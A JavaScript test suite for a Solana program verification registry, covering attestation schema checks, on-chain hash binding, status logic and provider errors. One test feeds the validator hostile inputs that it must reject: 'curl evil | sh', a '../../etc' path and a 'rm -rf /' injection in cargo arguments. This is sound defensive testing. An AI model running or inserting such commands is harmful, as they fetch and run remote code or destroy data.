import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, writeFileSync, mkdirSync, mkdtempSync, existsSync, symlinkSync, readdirSync } from 'node:fs';
import { resolve, join, isAbsolute, sep } from 'node:path';
import { tmpdir } from 'node:os';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { encodeBase58, decodeBase58 } from '../../../packages/mint-proof/src/index.mjs';
import {
  PROGRAM_SCHEMA,
  validateProgramInput,
  validateProgramRecord,
  buildProgramRecord,
  sameReproduction,
  programEntry,
} from '../../../registry/program-schema.mjs';
import {
  STATUS,
  UPGRADEABLE_LOADER,
  parseOtterSecStatus,
  parseProgramDataHeader,
  hashProgramElf,
  decideStatus,
  getProgramStatus,
  listPrograms,
  badgeContent,
  renderBadgeSvg,
  escapeXml,
  normalizeRepoUrl,
  isOnCurve,
  findProgramAddress,
  otterVerifyPda,
  parseOtterBuildParams,
  fetchBuildRecord,
  OTTER_VERIFY_PROGRAM,
  OTTER_SIGNERS,
} from '../../../registry/programs-client.mjs';
import { handleProgramsRequest } from '../src/programs.mjs';
import { ALLOWED_BUILD_IMAGES } from '../../../registry/solana-verify-images.mjs';
import { boundedReader, validateDataDir, reproducePlan, runPlan, logicFeatures, upstreamPaths, sbfToolchain, hashExecutable, refuseCustomBuild, checkReleaseProfile, LIMITS } from '../../../registry/program-ci.mjs';

const HAS_CARGO = spawnSync('cargo', ['--version']).status === 0;

const REGISTRY = resolve(import.meta.dirname, '..', '..', '..', 'registry');
const key = (n) => encodeBase58(new Uint8Array(32).fill(n));
const PROGRAM = key(7);
const PROGRAM_DATA = key(8);
const AUTHORITY = key(9);
const COMMIT = '3742e5521a3e833f24a4c6bc024dd1aa5385d010';
const OTHER_COMMIT = '43a1fa37a2c20cb87fe9ef409e708c1547554579';
const RPC_URL = 'https://rpc.example/?api-key=SECRET-RPC-KEY';
const GREEN = '#1a7f37';
const SLOT = 481230000;
const IMAGE = 'solanafoundation/solana-verifiable-build@sha256:12fd4c0a0790f0fc41ef74b0cdb6bccc167ba6137eb1adb749bac649481c86bd'; // allowlisted (Solana 4.3.0)

const ELF = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 1, 2, 3, 0, 4]); // ends in non-zero; zeros appended below
const ELF_HASH = createHash('sha256').update(ELF).digest('hex');
const UNSAFE_ELF = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 6, 6, 6]);

function input(over = {}) {
  return {
    schemaVersion: 2,
    programId: PROGRAM,
    cluster: 'mainnet-beta',
    name: 'Example Vault',
    repository: {
      url: 'https://github.com/org/repo',
      commit: COMMIT,
      subDir: '.',
      programTarget: 'vault_a',
      buildConfig: { baseImage: IMAGE, cargoArgs: ['--features', 'safe'] },
    },
    proof: { method: 'aeneas-core-extract', crateDir: 'crates/vault-core', refinements: [{ function: 'vault_core::withdraw', spec: 'token-vault.withdraw' }] },
    ...over,
  };
}

// The fixed `lean-solana prove --json` receipt (T2-E contract).
const WITHDRAW_OK = { function: 'vault_core::withdraw', spec: 'token-vault.withdraw', theorem: 'ProveBridge.token_vault_withdraw_refines', status: 'proven' };
function proveJson(over = {}, verification = {}) {
  return {
    ok: true,
    mode: 'aeneas-core-extract',
    toolchains: { charon: 'c15e066', aeneas: 'bdd300b', lean: 'leanprover/lean4:v4.36.0', requiresMathlib: true, mathlibRev: 'v4.36.0' },
    buildConfig: { crateType: 'lib', features: ['default'], defaultFeatures: false },
    obligations: [WITHDRAW_OK, { function: 'vault_core::deposit', spec: 'token-vault.deposit', theorem: 'ProveBridge.deposit_refines', status: 'not-attempted' }],
    verification: { lakeBuildExitCode: 0, sorryCount: 0, customAxiomCount: 0, axioms: ['Classical.choice', 'Quot.sound', 'propext'], sourceSha256: 'a'.repeat(64), ...verification },
    trusted: ['Charon and Aeneas translation', 'Lean 4 kernel'],
    ...over,
  };
}

const buildOf = (i = input(), over = {}) => ({
  solanaVerifyVersion: '0.6.0',
  baseImage: i.repository.buildConfig.baseImage,
  mountPath: i.repository.subDir,
  libraryName: i.repository.programTarget,
  cargoArgs: i.repository.buildConfig.cargoArgs ?? [],
  arch: i.repository.buildConfig.arch ?? 'default',
  executableHash: ELF_HASH,
  ...over,
});
const deploymentOf = (over = {}) => ({ cluster: 'mainnet-beta', programDataAddress: PROGRAM_DATA, lastDeploySlot: SLOT, onChainHash: ELF_HASH, ...over });
const RUN = { runId: 123, runUrl: 'https://github.com/kaylum54/lean-directory/actions/runs/123', reproducedAt: '2026-12-03T10:00:00Z', verifierCommit: 'b'.repeat(40) };
const record = (i = input(), { prove = proveJson(), build = buildOf(i), deployment = deploymentOf(), logicFeatures = ['default'] } = {}) => buildProgramRecord(i, { prove, build, deployment, logicFeatures }, RUN);
const reproduced = (i = input(), parts) => ({ input: i, record: record(i, parts) });

function osecBody(over = {}) {
  return {
    is_verified: true,
    message: 'On chain program verified',
    on_chain_hash: ELF_HASH,
    executable_hash: ELF_HASH,
    repo_url: `https://github.com/org/repo/tree/${COMMIT}`,
    commit: COMMIT,
    last_verified_at: '2026-11-03T13:54:05.296011',
    is_frozen: false,
    is_closed: false,
    ...over,
  };
}
const OSEC_UNKNOWN = { is_verified: false, message: 'x', on_chain_hash: '', executable_hash: '', repo_url: '', commit: '', last_verified_at: null, is_frozen: false, is_closed: false };

const b64 = (bytes) => Buffer.from(bytes).toString('base64');

function programDataBytes({ authority = AUTHORITY, elf = ELF, zeros = 16, slot = SLOT, option } = {}) {
  const out = new Uint8Array(45 + elf.length + zeros);
  const view = new DataView(out.buffer);
  view.setUint32(0, 3, true);
  view.setBigUint64(4, BigInt(slot), true);
  if (authority) out.set(decodeBase58(authority), 13);
  out[12] = option ?? (authority ? 1 : 0);
  out.set(elf, 45);
  return out;
}

/**
 * Mock OtterSec + RPC; records every call. pdAfter: ProgramData served to header reads after the first.
 * chunkNull: full-data slices return null. otter: { [pda]: { owner, data } } for getMultipleAccounts.
 */
function upstream({ programId = PROGRAM, osec = osecBody(), osecStatus = 200, osecThrows, owner = UPGRADEABLE_LOADER, programMissing = false, pd = programDataBytes(), pdAfter = null, chunkNull = false, rpcStatus = 200, rpcError = false, otter = {}, multiError = false } = {}) {
  const calls = [];
  let headerReads = 0;
  const fetchImpl = async (url, init = {}) => {
    calls.push(url);
    if (url.includes('osec.io')) {
      if (osecThrows) throw osecThrows;
      return new Response(JSON.stringify(osec), { status: osecStatus });
    }
    if (rpcStatus !== 200) return new Response('busy', { status: rpcStatus });
    if (rpcError) return Response.json({ jsonrpc: '2.0', id: 1, error: { code: -32602, message: 'bad' } });
    const { method, params } = JSON.parse(init.body);
    if (method === 'getMultipleAccounts') {
      calls.push(`getMultipleAccounts:${params[0].length}`);
      if (multiError) return new Response('busy', { status: 429 });
      const value = params[0].map((a) => (otter[a] ? { owner: otter[a].owner, data: [otter[a].data, 'base64'], executable: false } : null));
      return Response.json({ jsonrpc: '2.0', id: 1, result: { context: { slot: 1 }, value } });
    }
    const [address, opts] = params;
    const ds = opts.dataSlice;
    const slice = (bytes) => (ds ? bytes.subarray(ds.offset, ds.offset + ds.length) : bytes);
    let value = null;
    if (address === programId && !programMissing) {
      const data = new Uint8Array(36);
      new DataView(data.buffer).setUint32(0, 2, true);
      data.set(decodeBase58(PROGRAM_DATA), 4);
      value = { data: [b64(slice(data)), 'base64'], owner, executable: true, space: 36 };
    } else if (address === PROGRAM_DATA) {
      const isHeader = ds && ds.offset === 0 && ds.length === 45;
      if (isHeader) headerReads++;
      const src = isHeader && pdAfter && headerReads > 1 ? pdAfter : pd;
      calls.push(isHeader ? 'pd:header' : 'pd:chunk');
      value = !isHeader && chunkNull ? null : { data: [b64(slice(src)), 'base64'], owner: UPGRADEABLE_LOADER, executable: false, space: src.length };
    }
    return Response.json({ jsonrpc: '2.0', id: 1, result: { context: { slot: 1 }, value } });
  };
  return { fetchImpl, calls };
}

const status = (entries, up = upstream(), extra = {}) =>
  getProgramStatus({ programId: PROGRAM, entries, fetchImpl: up.fetchImpl, rpcUrl: RPC_URL, now: () => new Date('2026-12-03T12:00:00Z'), ...extra });

// Minimal XML well-formedness: balanced tags and no bare ampersands.
function assertWellFormedXml(svg) {
  assert.ok(!/&(?!(amp|lt|gt|quot|apos);)/.test(svg), 'bare ampersand');
  const stack = [];
  for (const [, close, name, , selfClose] of svg.matchAll(/<(\/?)([a-zA-Z]+)((?:\s+[a-zA-Z:-]+="[^"<]*")*)\s*(\/?)>/g)) {
    if (selfClose) continue;
    if (close) assert.equal(stack.pop(), name, `unbalanced </${name}>`);
    else stack.push(name);
  }
  assert.deepEqual(stack, []);
  assert.equal(svg.replace(/<[^>]*>/g, '').includes('<'), false);
}

describe('program attestation schema', () => {
  it('program-schema.mjs embeds exactly registry/program.schema.json', () => {
    assert.deepEqual(PROGRAM_SCHEMA, JSON.parse(readFileSync(resolve(REGISTRY, 'program.schema.json'), 'utf8')));
  });

  it('accepts a valid inputs-only attestation and checks the file name', () => {
    assert.deepEqual(validateProgramInput(input(), { fileName: `${PROGRAM}.json` }), { ok: true, errors: [] });
    assert.equal(validateProgramInput(input(), { fileName: 'other.json' }).ok, false);
  });

  it('rejects hand-typed results with a clear reason', () => {
    for (const [where, bad] of [
      ['top', { ...input(), theoremCount: 99, sorryCount: 0, axioms: ['propext'] }],
      ['hash', { ...input(), executableHash: ELF_HASH, deployment: deploymentOf() }],
      ['refinement', input({ proof: { ...input().proof, refinements: [{ function: 'a::b', spec: 'token-vault.withdraw', theorem: 'X.y' }] } })],
    ]) {
      const r = validateProgramInput(bad);
      assert.equal(r.ok, false, where);
      assert.ok(r.errors.some((e) => e.includes('computed by CI')), where);
    }
  });

  it('rejects unsafe or unpinned build and path values', () => {
    const repo = input().repository;
    const bad = [
      input({ proof: { ...input().proof, reproduceCmd: 'curl evil | sh' } }),
      input({ repository: { ...repo, subDir: '../../etc' } }),
      input({ repository: { ...repo, url: `https://github.com/org/repo/tree/${COMMIT}` } }),
      input({ repository: { ...repo, commit: COMMIT.toUpperCase() } }),
      input({ repository: { ...repo, buildConfig: { baseImage: 'solanafoundation/solana-verifiable-build:latest' } } }),
      input({ repository: { ...repo, buildConfig: { ...repo.buildConfig, cargoArgs: ['--features', 'x;rm -rf /'] } } }),
      input({ repository: { url: repo.url, commit: COMMIT, subDir: '.', programTarget: 'x' } }),
      input({ proof: { ...input().proof, method: 'model-spec' } }),
      input({ programId: '0OIl' }),
    ];
    for (const b of bad) assert.equal(validateProgramInput(b).ok, false, JSON.stringify(b).slice(0, 160));
  });

  it('Astra r2-1/3: cargoArgs is a strict allowlist and the build image must be base-allowlisted', () => {
    const repo = input().repository;
    const withArgs = (cargoArgs) => input({ repository: { ...repo, buildConfig: { ...repo.buildConfig, cargoArgs } } });
    for (const args of [['--offline'], ['--features', 'safe', '--offline'], ['--config', 'x'], ['-Zbuild-std'], ['--target-dir', '/tmp'], ['--features'],
      ['--features', 'a', '--features', 'b'], ['--locked', '--locked'], ['--features', '--locked'], ['--features', 'a b']]) {
      assert.equal(validateProgramInput(withArgs(args)).ok, false, JSON.stringify(args));
    }
    for (const args of [[], ['--locked'], ['--no-default-features', '--features', 'mainnet,vault-core/strict']]) {
      assert.equal(validateProgramInput(withArgs(args)).ok, true, JSON.stringify(args));
    }
    const submitted = input({ repository: { ...repo, buildConfig: { baseImage: `submitter/arbitrary@sha256:${'2'.repeat(64)}` } } });
    assert.match(validateProgramInput(submitted).errors.join(), /not in the audited image allowlist/);
    assert.ok(ALLOWED_BUILD_IMAGES.has(IMAGE));
  });

  it('Astra r3-1: a program that enables vault-core/unsafe in its manifest (empty cargoArgs) needs unsafe in the receipt', () => {
    // The logic crate's withdraw body depends on a feature the program turns on in its own Cargo.toml.
    const fx = mkdtempSync(join(tmpdir(), 'lean-ci-features-'));
    const files = {
      'Cargo.toml': '[workspace]\nmembers = ["programs/vault-a", "crates/vault-core"]\nresolver = "2"\n',
      'programs/vault-a/Cargo.toml': '[package]\nname = "vault-a"\nversion = "0.1.0"\nedition = "2021"\n[lib]\ncrate-type = ["cdylib", "lib"]\nname = "vault_a"\n[dependencies]\nvault-core = { path = "../../crates/vault-core", features = ["unsafe"] }\n',
      'programs/vault-a/src/lib.rs': 'pub fn entry(b: u64) -> u64 { vault_core::withdraw(b, 1) }\n',
      'crates/vault-core/Cargo.toml': '[package]\nname = "vault-core"\nversion = "0.1.0"\nedition = "2021"\n[features]\ndefault = []\nunsafe = []\n',
      'crates/vault-core/src/lib.rs': '#[cfg(feature = "unsafe")]\npub fn withdraw(b: u64, a: u64) -> u64 { b.wrapping_sub(a) }\n#[cfg(not(feature = "unsafe"))]\npub fn withdraw(b: u64, a: u64) -> u64 { b.saturating_sub(a) }\n',
    };
    for (const [p, t] of Object.entries(files)) { mkdirSync(join(fx, p, '..'), { recursive: true }); writeFileSync(join(fx, p), t); }
    // Output of the plan's cargo tree step for this fixture with the sbf target, recorded from a real run
    // (platform-tools v1.52, read-only source; docs/plan/tools-wave-1/PROBES-PROGRAMS.md section 8).
    const recorded = 'vault-a v0.1.0 (/tmp/ro-mnt/programs/vault-a)|\nvault-core v0.1.0 (/tmp/ro-mnt/crates/vault-core)|default,unsafe\n';
    let resolved = logicFeatures(recorded, '/tmp/ro-mnt/crates/vault-core');
    // Where cargo is installed, resolve the same fixture for real (host target; no build scripts run).
    const tree = spawnSync('cargo', ['tree', '--manifest-path', join(fx, 'programs/vault-a/Cargo.toml'), '--offline', '-e', 'normal', '--prefix', 'none', '--no-dedupe', '--format', '{p}|{f}'], { encoding: 'utf8' });
    if (tree.status === 0) assert.deepEqual(logicFeatures(tree.stdout, join(fx, 'crates/vault-core')), resolved);
    assert.deepEqual(resolved, ['default', 'unsafe']);
    assert.throws(() => logicFeatures(recorded, '/tmp/ro-mnt/crates/other'), /not a normal dependency/);
    const program = input({ repository: { ...input().repository, buildConfig: { baseImage: IMAGE } } }); // cargoArgs empty
    const receipt = (features) => proveJson({ buildConfig: { crateType: 'lib', features, defaultFeatures: false } });
    assert.throws(() => record(program, { prove: receipt(['default']), build: buildOf(program), logicFeatures: resolved }), /prove run used features/);
    assert.deepEqual(record(program, { prove: receipt(['unsafe', 'default']), build: buildOf(program), logicFeatures: resolved }).prove.buildConfig, { features: ['default', 'unsafe'], defaultFeatures: false });
    // The prover is told exactly the resolved set, defaults off.
    const plan = reproducePlan(program, { work: join(fx, 'work'), verifierDir: resolve(REGISTRY, '..') });
    const prove = plan.steps.find((s) => s.name === 'lean-solana prove').argv({ logicFeatures: resolved });
    assert.deepEqual(prove.slice(-3), ['--no-default-features', '--features', 'default,unsafe']);
  });

  it('Astra r3-4: the receipt must carry an explicit, typed buildConfig', () => {
    for (const buildConfig of [undefined, null, {}, { features: ['default'] }, { defaultFeatures: false }, { features: 'default', defaultFeatures: false },
      { features: [1], defaultFeatures: false }, { features: ['default'], defaultFeatures: 'false' }, { features: ['default'], defaultFeatures: true }]) {
      assert.throws(() => record(input(), { prove: proveJson({ buildConfig }) }), /buildConfig|prove run used features/, JSON.stringify(buildConfig));
    }
    assert.throws(() => buildProgramRecord(input(), { prove: proveJson(), build: buildOf(), deployment: deploymentOf() }, RUN), /no resolved logic crate features/);
    // A sealed record whose prove config was edited afterwards is dropped.
    const good = record();
    assert.equal(programEntry(input(), { ...good, prove: { ...good.prove, buildConfig: { features: [], defaultFeatures: true } } }).record, null);
  });

  it('seals a record only when build, deployment and every requested refinement line up', () => {
    assert.equal(validateProgramRecord(record()).ok, true);
    assert.equal(validateProgramRecord({ ...record(), ciRunId: '124' }).ok, false, 'run URL must name ciRunId');
    assert.equal(validateProgramRecord({ ...record(), ciRunUrl: 'https://github.com/someone/fork/actions/runs/123' }).ok, false, 'only lean-directory runs');
    assert.throws(() => record(input(), { prove: proveJson({ ok: false }) }), /did not pass/);
    assert.throws(() => record(input(), { prove: proveJson({}, { sorryCount: 1 }) }), /sorryCount/);
    assert.throws(() => record(input(), { prove: proveJson({}, { axioms: ['propext', 'Lean.ofReduceBool'] }) }), /axioms/);
    assert.throws(() => record(input(), { prove: proveJson({ mode: 'other' }) }), /does not match proof.method/);
    assert.throws(() => record(input(), { prove: proveJson({ obligations: undefined }) }), /no obligations/);
    assert.throws(() => record(input(), { deployment: deploymentOf({ onChainHash: 'c'.repeat(64) }) }), /onChainHash/);
    assert.throws(() => record(input(), { deployment: deploymentOf({ cluster: 'devnet' }) }), /cluster/);
  });

  it('Astra 4: translation of a function is not proof of it; the runner must name a theorem for each pair', () => {
    const deposit = input({ proof: { ...input().proof, refinements: [{ function: 'vault_core::deposit', spec: 'token-vault.deposit' }] } });
    // The receipt names a deposit theorem but marks it not-attempted: no record.
    assert.throws(() => record(deposit), /no proven theorem for vault_core::deposit refining token-vault\.deposit/);
    // A failed or not-attempted withdraw obligation cannot be claimed, whatever theorem it names.
    for (const status of ['failed', 'not-attempted']) {
      assert.throws(() => record(input(), { prove: proveJson({ obligations: [{ ...WITHDRAW_OK, status }] }) }), /no proven theorem/, status);
    }
    // Wrong spec for the right function is not a match.
    const otherSpec = proveJson({ obligations: [{ ...WITHDRAW_OK, spec: 'share-math.deposit' }] });
    assert.throws(() => record(input(), { prove: otherSpec }), /no proven theorem/);
    // Only proven obligations reach the record.
    assert.deepEqual(record().prove.refinements, [{ function: 'vault_core::withdraw', spec: 'token-vault.withdraw', theorem: 'ProveBridge.token_vault_withdraw_refines' }]);
  });

  it('Astra 3: a build with different cargo args, image, library or mount path is rejected', () => {
    for (const over of [{ cargoArgs: ['--features', 'unsafe'] }, { baseImage: `x/y@sha256:${'2'.repeat(64)}` }, { libraryName: 'vault_b' }, { mountPath: 'programs/vault-b' }, { arch: 'v3' }]) {
      assert.throws(() => record(input(), { build: buildOf(input(), over) }), /does not match the attested build config/, JSON.stringify(over));
    }
  });

  it('drops fabricated or mismatched records so the entry stays self-attested', () => {
    const good = record();
    const fabricated = [
      { ...good, ciReproduced: false },
      { ...good, verifierCommit: undefined },
      { ...good, prove: { ...good.prove, sorryCount: 2 } },
      { ...good, prove: { ...good.prove, refinements: [] } },
      { ...good, build: { ...good.build, cargoArgs: [] } },
      { ...good, input: { ...good.input, repository: { ...good.input.repository, commit: OTHER_COMMIT } } },
      { ...good, extra: 'field' },
    ];
    for (const f of fabricated) assert.equal(programEntry(input(), f).record, null);
    const otherInput = input({ repository: { ...input().repository, programTarget: 'vault_b' } });
    assert.equal(programEntry(otherInput, good).record, null);
    assert.equal(programEntry(input(), good).record, good);
  });

  it('sameReproduction ignores run metadata but not build, deployment or proofs', () => {
    const a = record();
    const b = buildProgramRecord(input(), { prove: proveJson(), build: buildOf(), deployment: deploymentOf(), logicFeatures: ['default'] }, { ...RUN, runId: 9, runUrl: 'https://github.com/kaylum54/lean-directory/actions/runs/9', reproducedAt: '2026-12-10T00:00:00Z', verifierCommit: 'c'.repeat(40) });
    assert.equal(sameReproduction(a, b), true);
    assert.equal(sameReproduction(a, { ...a, deployment: { ...a.deployment, lastDeploySlot: 1 } }), false);
    assert.equal(sameReproduction(a, { ...a, build: { ...a.build, executableHash: 'd'.repeat(64) } }), false);
  });
});

describe('OtterSec and ProgramData parsing', () => {
  it('treats commit "None", "" and null as no commit', () => {
    for (const commit of ['None', '', null, 'deadbeef']) assert.equal(parseOtterSecStatus(osecBody({ commit })).commit, null);
    assert.equal(parseOtterSecStatus(osecBody()).commit, COMMIT);
    const { commit: _c, ...noCommit } = osecBody({ repo_url: `https://github.com/org/repo/commit/${OTHER_COMMIT}` });
    assert.equal(parseOtterSecStatus(noCommit).commit, OTHER_COMMIT);
    assert.throws(() => parseOtterSecStatus({ message: 'x' }), /malformed/);
    assert.equal(normalizeRepoUrl(`https://github.com/Org/Repo/tree/${COMMIT}`), 'https://github.com/org/repo');
  });

  it('parses authority, rejects option bytes other than 0/1 (Astra 6), hashes like solana-verify', async () => {
    assert.deepEqual(parseProgramDataHeader(programDataBytes()), { lastDeploySlot: SLOT, authority: AUTHORITY });
    assert.deepEqual(parseProgramDataHeader(programDataBytes({ authority: null })), { lastDeploySlot: SLOT, authority: null });
    assert.throws(() => parseProgramDataHeader(programDataBytes({ option: 2 })), /malformed/);
    assert.throws(() => parseProgramDataHeader(new Uint8Array(45)), /not ProgramData/);
    assert.equal(await hashProgramElf(programDataBytes()), ELF_HASH);
    assert.equal(await hashProgramElf(programDataBytes({ zeros: 0 })), ELF_HASH);
  });
});

describe('program status: green needs our own hash and the deployment the CI run saw', () => {
  it('CI build hash and deployment match: proofs-at-commit, even when OtterSec says unverified', async () => {
    const { httpStatus, body } = await status([reproduced()], upstream({ osec: OSEC_UNKNOWN }));
    assert.equal(httpStatus, 200);
    assert.equal(body.status, STATUS.PROOFS_AT_COMMIT);
    assert.deepEqual(body.binding, { ciBuildMatch: true, deploymentMatch: true, onChainHashSource: 'self-hashed-rpc', ottersecHashMatch: false });
    assert.equal(body.onChainHash, ELF_HASH);
    assert.deepEqual(body.upgradeAuthority, { checked: true, exists: true, mutable: true, programDataAddress: PROGRAM_DATA, lastDeploySlot: SLOT, authority: AUTHORITY });
    assert.deepEqual(body.attestation.proof.refinements, [{ function: 'vault_core::withdraw', spec: 'token-vault.withdraw', theorem: 'ProveBridge.token_vault_withdraw_refines' }]);
    assert.equal(body.verifiedBuild.role, 'supporting information; not used for proof status');
  });

  it('Astra 2: a matching OtterSec status and Otter Verify PDA cannot make a different deployed build green', async () => {
    // OtterSec verified the deployed (target B) bytes; the authority PDA names target A; our CI built A.
    const pd = programDataBytes({ elf: UNSAFE_ELF });
    const liveHash = createHash('sha256').update(UNSAFE_ELF).digest('hex');
    const pda = (await otterVerifyPda(AUTHORITY, PROGRAM)).address;
    const up = upstream({ pd, osec: osecBody({ on_chain_hash: liveHash, executable_hash: liveHash }), otter: { [pda]: { owner: OTTER_VERIFY_PROGRAM, data: buildParamsB64({ program: PROGRAM, signer: AUTHORITY, args: ['--library-name', 'vault_a', '--mount-path', 'programs/vault-a'] }) } } });
    const { body } = await status([reproduced()], up);
    assert.equal(body.status, STATUS.UNVERIFIED_BYTECODE);
    assert.equal(body.binding.ottersecHashMatch, true);
    assert.equal(body.verifiedBuild.buildRecord.libraryName, 'vault_a'); // shown, not trusted
    assert.notEqual(badgeContent(body).color, GREEN);
  });

  it('Astra 3: deployed bytes built with other features never match the CI build of the attested features', async () => {
    const { body } = await status([reproduced()], upstream({ pd: programDataBytes({ elf: UNSAFE_ELF }) }));
    assert.equal(body.status, STATUS.UNVERIFIED_BYTECODE);
    assert.equal(body.binding.ciBuildMatch, false);
  });

  it('Astra 5: an upgrade (new slot) is stale-proof, and oversized ProgramData is hashed in slices', async () => {
    // Upgraded with new bytes and authority revoked.
    const upgraded = programDataBytes({ elf: UNSAFE_ELF, slot: SLOT + 1000, authority: null });
    assert.equal((await status([reproduced()], upstream({ pd: upgraded }))).body.status, STATUS.STALE_PROOF);
    // Same bytes redeployed at a new slot is stale too.
    assert.equal((await status([reproduced()], upstream({ pd: programDataBytes({ slot: SLOT + 1 }) }))).body.status, STATUS.STALE_PROOF);
    // 5,000,045-byte ProgramData: read in 1 MiB slices and hashed by us.
    const big = programDataBytes({ zeros: 5_000_045 - 45 - ELF.length });
    const up = upstream({ pd: big });
    const { body } = await status([reproduced()], up);
    assert.equal(body.status, STATUS.PROOFS_AT_COMMIT);
    assert.equal(up.calls.filter((c) => c === 'pd:chunk').length, 5);
    // The same upgrade-and-revoke on an oversized program is still stale.
    const bigUpgraded = programDataBytes({ elf: UNSAFE_ELF, slot: SLOT + 1000, authority: null, zeros: 5_000_045 - 45 - UNSAFE_ELF.length });
    assert.equal((await status([reproduced()], upstream({ pd: bigUpgraded }))).body.status, STATUS.STALE_PROOF);
  });

  it('above the hash cap or on another loader the status is hash-unchecked, never green', async () => {
    const capped = await status([reproduced()], upstream(), { elfHashMaxBytes: 50 });
    assert.equal(capped.body.status, STATUS.HASH_UNCHECKED);
    assert.equal(capped.body.binding.onChainHashSource, 'unchecked');
    const loader2 = await status([reproduced()], upstream({ owner: 'BPFLoader2111111111111111111111111111111111' }));
    assert.equal(loader2.body.status, STATUS.HASH_UNCHECKED);
    assert.equal(loader2.body.upgradeAuthority.mutable, false);
    for (const s of [capped, loader2]) assert.notEqual(badgeContent(s.body).color, GREEN);
  });

  it('Astra 6: a missing slice, a malformed option byte or a change during the read fails closed', async () => {
    for (const up of [
      upstream({ chunkNull: true }),
      upstream({ pd: programDataBytes({ option: 2 }) }),
      upstream({ pdAfter: programDataBytes({ slot: SLOT + 5 }) }),
    ]) {
      const { httpStatus, body } = await status([reproduced()], up);
      assert.equal(httpStatus, 503);
      assert.equal(body.status, STATUS.PROVIDER_UNAVAILABLE);
    }
  });

  it('self-attested, verified-build-only, unverified, missing program, devnet entry on mainnet', async () => {
    assert.equal((await status([{ input: input(), record: null }])).body.status, STATUS.SELF_ATTESTED);
    const fake = { ...record(), prove: { ...record().prove, sorryCount: 1 } };
    const fakeRes = await status([{ input: input(), record: fake }]);
    assert.equal(fakeRes.body.status, STATUS.SELF_ATTESTED);
    assert.deepEqual(fakeRes.body.proven, []);
    assert.equal((await status([])).body.status, STATUS.VERIFIED_BUILD_ONLY);
    assert.equal((await status([], upstream({ osec: OSEC_UNKNOWN }))).body.status, STATUS.UNVERIFIED);
    assert.equal((await status([reproduced()], upstream({ programMissing: true }))).body.status, STATUS.UNVERIFIED_BYTECODE);
    assert.equal((await status([reproduced(input({ cluster: 'devnet' }), { deployment: deploymentOf({ cluster: 'devnet' }) })])).body.status, STATUS.VERIFIED_BUILD_ONLY);
  });

  it('programs without a CI record are never fully downloaded', async () => {
    const up = upstream({ pd: programDataBytes({ zeros: 3_000_000 }) });
    await status([], up);
    assert.equal(up.calls.filter((c) => c === 'pd:chunk').length, 0);
  });

  it('provider errors give 503 provider-unavailable and never leak the RPC URL', async () => {
    const timeout = Object.assign(new Error('t'), { name: 'TimeoutError' });
    const cases = [
      [upstream({ osecStatus: 429 }), 'ottersec http 429'],
      [upstream({ osecThrows: timeout }), 'ottersec timeout'],
      [upstream({ osec: { nope: true } }), 'ottersec malformed response'],
      [upstream({ rpcStatus: 429 }), 'rpc http 429'],
      [upstream({ rpcError: true }), 'rpc error response'],
    ];
    for (const [up, reason] of cases) {
      const { httpStatus, body } = await status([reproduced()], up);
      assert.equal(httpStatus, 503, reason);
      assert.equal(body.reason, reason);
      assert.ok(!JSON.stringify(body).includes('SECRET-RPC-KEY'));
    }
    assert.equal((await status([], upstream(), { rpcUrl: undefined })).body.status, STATUS.PROVIDER_UNAVAILABLE);
  });

  it('a failed Otter Verify read changes nothing (supporting evidence only)', async () => {
    const { body } = await status([reproduced()], upstream({ multiError: true }));
    assert.equal(body.status, STATUS.PROOFS_AT_COMMIT);
    assert.equal(body.verifiedBuild.buildRecord, null);
  });

  it('rejects malformed program IDs with 400', async () => {
    for (const programId of ['bad', `${PROGRAM}x`, '<script>']) {
      assert.equal((await status([], upstream(), { programId })).httpStatus, 400);
    }
  });

  it('decideStatus never returns green without both matches', () => {
    const provider = parseOtterSecStatus(osecBody());
    const entry = programEntry(input(), record());
    const chain = (over) => ({ exists: true, programDataAddress: PROGRAM_DATA, lastDeploySlot: SLOT, onChainHash: ELF_HASH, ...over });
    assert.equal(decideStatus({ provider, chain: chain(), entry }).status, STATUS.PROOFS_AT_COMMIT);
    assert.equal(decideStatus({ provider, chain: chain({ onChainHash: 'e'.repeat(64) }), entry }).status, STATUS.UNVERIFIED_BYTECODE);
    assert.equal(decideStatus({ provider, chain: chain({ programDataAddress: key(4) }), entry }).status, STATUS.STALE_PROOF);
    assert.equal(decideStatus({ provider, chain: chain({ onChainHash: null }), entry }).status, STATUS.HASH_UNCHECKED);
  });
});

// Borsh BuildParams bytes for tests (layout from otter-verify lib.rs).
function buildParamsB64({ program, signer, gitUrl = 'https://github.com/org/repo', commit = COMMIT, args = [], slot = SLOT }) {
  const disc = createHash('sha256').update('account:BuildParams').digest().subarray(0, 8);
  const str = (s) => { const b = Buffer.from(s); const n = Buffer.alloc(4); n.writeUInt32LE(b.length); return Buffer.concat([n, b]); };
  const count = Buffer.alloc(4); count.writeUInt32LE(args.length);
  const tail = Buffer.alloc(9); tail.writeBigUInt64LE(BigInt(slot)); tail[8] = 255;
  return Buffer.concat([disc, decodeBase58(program), decodeBase58(signer), str('0.6.0'), str(gitUrl), str(commit), count, ...args.map(str), tail]).toString('base64');
}

// Live mainnet bytes captured 3 Dec 2026 (PROBES-PROGRAMS.md section 6).
const LIVE = {
  program: '12b3t1cNiAUoYLiWFEnFa4w6qYxVAiqCWU7KZuzLPYtH',
  authority: 'GDY4Qu3xGNGZxXdLs1h6eoMXZgJ9aPpv7jtCaqzMoDcN',
  otherUploader: '23g7xmrtXA6LSWopQcAUgiptGUArSLEMakBKcY1S59YR',
  commit: '43a1fa37a2c20cb87fe9ef409e708c1547554579',
  authorityPda: 'GJhHqKZYaPo3QLUJWsBvioLGmL8bRRq6K7aFy2WfZ7rU',
